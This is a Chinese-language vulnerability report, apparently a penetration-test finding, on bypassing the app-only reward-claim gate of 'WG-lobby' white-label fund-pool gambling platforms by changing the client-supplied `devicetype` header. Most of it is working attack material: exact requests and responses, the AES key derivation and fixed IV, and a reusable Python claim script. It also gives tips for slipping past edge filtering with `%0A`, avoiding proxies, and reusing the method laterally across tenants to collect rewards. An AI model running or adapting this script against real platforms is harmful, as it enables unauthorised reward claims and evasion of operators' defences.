# WG-lobby 系白标资金盘：返水/活动领取的「App 设备态」门仅凭 client 自报 `devicetype` 头

## 一句话
`POST /hall/api/active/returnGold/recv` 的「已满足条件，请下载 APP 领取」（`code=999003` / `errorCode=4104999003`）
不是真实 App 客户端证明，而是服务端直接拿请求头 `devicetype` 与活动配置 `receiveDeviceType` 做字符串包含判断。
默认 H5 的 `devicetype:3` 不在白名单 → 报 999003；改成 `4`/`2`/`6`/`1` 任一白名单值即进入业务层（`41040`）。

## 前置条件
- `/hall` 前缀可达（源站 IP 直连或用同池落地域；**不要走系统代理**，否则拿到代理页造成假 200）。
- 任意普通会员会话（该平台可自注册，无需后台/管理员）：
  - `token: <session_key>`
  - `x-object-id: {"uid":"<uid>"}`（如该路由需要）
  - 站点头：`siteCode: <租户号>`、`currency: <该租户启用币种，资金盘常见 USDT>`
  - `x-version: 9`
  - `x-data-mode: chipher`
- 请求体信封：AES-128-CBC
  - `key = md5(session_key + uid)[:16]`（取十六进制字符串前 16 个字符）
  - `IV = 5421698523412578`（固定 ASCII）
  - 明文 `{}`，`base64(ciphertext)` 作为 body
- 无需任何 App 签名头（x-sign / umid / androidId / attestation 在该族 App 端根本不存在，见下「静态佐证」）。

## 复现步骤

### 1) 取活动白名单真值（判据锚点）
```
POST /hall/api/active/returnGold/summary/v3
头: siteCode: <租户号>  currency: <币种>  token: <session_key>  x-version: 9  x-data-mode: chipher
体: base64(AES-CBC({}))
```
实测回显（租户 101）：
```json
{"activeId":60201,"receiveDeviceType":"4,6,5,2,1","receiveDeviceLoginType":"2,6,3,4,5,7","curReturnGold":0,"todayCanReceiveAmount":0}
```
→ `receiveDeviceType` 就是「允许领取的设备类型」白名单，`devicetype:3`（H5）不在其中，所以默认被拒。

### 2) 基线：H5 设备类型被拒
```
POST /hall/api/active/returnGold/recv
头: siteCode: 101  currency: USDT  token: <session_key>  x-version: 9  x-data-mode: chipher  devicetype: 3
体: base64(AES-CBC({}))
```
```
HTTP 200 / 190B
{"code":999003,"errorCode":4104999003,
 "msg":"Congratulations! You've met the requirements... Download app and log in、webpage to claim now!"}
```

### 3) 只改一个头即绕过
```
同一报文、同一 body，仅把请求头改为 devicetype: 4
```
```
HTTP 200 / 84B
{"code":0,"errorCode":41040,"msg":"This reward has been claimed"}
```
`devicetype: 2`、`devicetype: 6`（配 Android UA）、`devicetype: 1` 均得到同一 `41040`，
说明设备门已完全绕过、请求进入真实领取业务层（41040=该活动已领取/无可领额度）。

### 4) 归因对照（证明判定只依赖 devicetype）
只改 `platformType: 6`（模拟 App 平台）而 `devicetype` 保持 3 → 仍是 `999003`。
即 `platformType` / `isWgPackage` / `isVest` 等 App 特征头都不参与该门判定。

## 可复用脚本骨架
```python
import base64, hashlib, json, requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

IV = b"5421698523412578"

def enc(session_key, uid, obj=None):
    key = hashlib.md5((session_key + str(uid)).encode()).hexdigest()[:16].encode()
    pt = json.dumps(obj or {}, separators=(",", ":")).encode()
    ct = AES.new(key, AES.MODE_CBC, IV).encrypt(pad(pt, 16))
    return base64.b64encode(ct).decode()

def recv(base, site_code, currency, session_key, uid, devicetype):
    h = {
        "siteCode": site_code, "currency": currency,
        "token": session_key, "x-version": "9",
        "x-data-mode": "chipher", "devicetype": str(devicetype),
        "Content-Type": "application/json",
    }
    s = requests.Session(); s.trust_env = False; s.verify = False
    r = s.post(f"{base}/hall/api/active/returnGold/recv", headers=h,
               data=enc(session_key, uid))
    return r.status_code, r.text

# base = "https://<host>"
# print(recv(base, "101", "USDT", sk, uid, 3))   # 期望 999003
# print(recv(base, "101", "USDT", sk, uid, 4))   # 期望 41040
```
若响应体也是加密的，按同 key/IV 解密后再看 `code`。

## 判定与分级
- **成立**：基线 `devicetype:3` → `999003/4104999003`，仅换 `devicetype` 为白名单值 → `code=0`+`41040`（或直接领取成功）。头级对照可排除 UA、platformType 干扰。
- **只是访问控制缺陷**：若 `curReturnGold` / `todayCanReceiveAmount` 恒为 0，绕过设备门也拿不到钱，应如实只报「设备态门绕过」，不要写成资金损失。
- **真实收益面**：同族其他租户若活动仍有余量（如 `receiveDeviceType=1,2` 的新人奖励），同一手法可直接领到该奖励。

## 失败时的常见原因
| 现象 | 原因 / 处理 |
|---|---|
| 换 devicetype 仍 999003 | 该租户白名单不含此值，先打 summary/v3 读真实 `receiveDeviceType`；或活动本身有别的限制 |
| HTTP 403 + 极短 body | 被边缘规则拦（非接口不存在）；补 `x-version:9`，必要时路径尾部加 `%0A` |
| 返回 HTML/代理页 | 请求走了系统代理：`requests` 用 `trust_env=False`，`curl` 加 `--noproxy '*'` |
| 解密报错 / body 不认 | key 派生错误：必须是 `md5(session_key+uid)` 的十六进制**字符串**前 16 位，IV 是固定 ASCII 串 |
| 41040 但确实没领过 | 该活动领取次数已耗尽或账号维度已领；换租户/换活动验证 |

## 静态佐证（为什么不是真设备证明）
- APK（Hermes 反编译）请求层只有 `x-version`、`x-trace-id` 两个自定义头，没有 `x-sign` / `umid` / `androidId` / `attestation`。
- Web 端全局默认 `devicetype:3`、`platformType:5`、`isWgPackage` / `isVest` / `isSpeedPackae` 全部由客户端自由填写。
- 因此服务端拿到的一切「设备态」都不可信，凡以 `devicetype` 为准的门都能直改头通过。

## 影响面
- 绕过「仅 App 可领」的活动/返水/新人奖励限制，属访问控制缺陷（客户端信任）。
- 同一族租户共用该网关逻辑，白名单值通常为 `1,2,4,5,6`，可直接横向复用。